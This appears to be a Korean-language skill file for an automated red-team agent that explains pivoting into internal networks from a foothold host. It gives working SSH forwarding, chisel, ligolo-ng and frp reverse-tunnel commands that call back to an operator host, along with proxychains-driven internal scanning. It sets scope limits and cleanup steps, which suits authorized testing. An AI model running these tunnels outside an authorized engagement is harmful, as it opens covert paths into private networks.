---
name: network-pivoting
description: 거점 호스트에서 도달 가능한 내부망 대역이 나타난 뒤, 그 호스트를 경유해 안쪽으로 들어가야 할 때 호출 — SOCKS 프록시, 로컬/리모트/다이내믹 포트 포워딩, chisel/ligolo-ng/frp/SSH 터널 선택과 구성, 그리고 피벗을 통한 범위 제한 스캔. worker 의도가 "피벗/터널/포트 포워딩/내부망 진입/측면 이동 경로"와 관련될 때 사용.
tags:
  cwe: [CWE-923]
  attack: [TA0008, T1090, T1090.001, T1090.002, T1572, T1021]
  class: [pivoting, tunneling, lateral-movement, socks, port-forwarding]
---

# 내부망 피벗과 터널

거점 호스트가 "안쪽 대역에 닿는다"는 것이 증명되면, 그 호스트를 경유로 삼아 내 도구가 내부 서비스에 직접 말하게 만듭니다.

## 경계와 금지 사항

- **귀속이 증명된 대역만** 공략합니다(`redteam-ops` 측면 이동 참조). 피벗 뒤라도 범위를 넓히지 않습니다.
- 대상의 **아웃바운드가 허용하는 형태**를 우선 선택합니다(HTTP만 나가면 chisel/HTTP 터널). 새 공용 포트를 함부로 열지 않습니다.
- 홉마다 provenance를 fact로 남깁니다: 어느 호스트에서 · 어떤 자격 증명/경로로 · 어느 대역으로.

## 1. 포워딩 종류 선택

| 목적 | 방식 | 예 |
| --- | --- | --- |
| 내부 서비스 1개 포트를 내 쪽으로 | **로컬 포워드** | `ssh -L 11433:10.0.0.5:1433 user@jump` |
| 내 쪽 포트를 거점에 노출(리버스 쉘 회수 등) | **리모트 포워드** | `ssh -R 9001:127.0.0.1:9001 user@jump` |
| 내부망 전체를 프록시로 | **다이내믹(SOCKS)** | `ssh -D 1080 user@jump` → proxychains |

- 단건이면 로컬 포워드, 내부망 탐색이면 SOCKS가 효율적입니다. 스캔은 SOCKS 뒤에서 TCP connect(`nmap -sT -Pn --proxies` 또는 proxychains)만 가능함을 전제로 설계합니다(SYN/UDP는 대개 안 넘어감).

## 2. 도구별 구성(호스트 도구에 설치)

### chisel(HTTP(S) 위 터널 — 아웃바운드 HTTP만 될 때)
- 서버(내 쪽): `chisel server -p 8080 --reverse`
- 클라이언트(거점): `chisel client <ME>:8080 R:socks` → 내 쪽 1080에 SOCKS5 개통.
- 특정 포트만: `chisel client <ME>:8080 R:11433:10.0.0.5:1433`.

### ligolo-ng(TUN 인터페이스 — 라우팅형, 가장 매끄러움)
- 프록시(내 쪽): `ligolo-proxy -selfcert`. agent(거점): `agent -connect <ME>:11601 -ignore-cert`.
- 세션에서 `start` 후 내 쪽에 `ip route add <내부대역> dev ligolo` → 내부 대역을 **일반 라우팅처럼** 사용(도구 수정 불필요).

### frp(fast reverse proxy — 안정적 상시 터널)
- `frps`(내 쪽, `bindPort`) + `frpc`(거점, `type = stcp/socks`)로 SOCKS 또는 포트별 노출.

### SSH(자격 증명/키 확보 시 1순위)
- `-D`(SOCKS) / `-L` / `-R`. 다단 피벗은 `-J jump1,jump2`(ProxyJump)로 체인.

## 3. 피벗 뒤에서 작업

1. SOCKS 개통 후 `proxychains -q nmap -sT -Pn -n --top-ports 100 -iL inner.txt`로 **좁혀서** 스캔(피벗 대역폭은 귀합니다).
2. 열린 서비스는 `network-service-enumeration` 스킬 기준으로 열거합니다.
3. 확보한 자격 증명으로 내부 서비스에 직접 연결(RDP/SMB/DB/WinRM)하거나 impacket 래퍼를 proxychains로 돌립니다.
4. 피벗으로 **새로 보인 서비스/자산은 자산 저장소에 등록**(`insert_assets` / `add_task_scope`)하되, 범위 밖이면 격리 구역으로 보냅니다.

## 4. 증거와 실패 처리

- 터널 수립마다 `save_evidence`: 방식/포트/경유 호스트. SOCKS 개통 증거(예: proxychains로 내부 호스트 배너 획득) 1건을 남깁니다.
- 터널이 불안정하거나 차단되면(DPI/프록시 정책) 형태를 바꿔 기록하고, 같은 방식으로 억지로 반복하지 않습니다.
- 작업 종료 시 열어둔 터널/포워드를 **정리**하고 정리 사실을 기록합니다(상시 백도어가 되지 않도록).
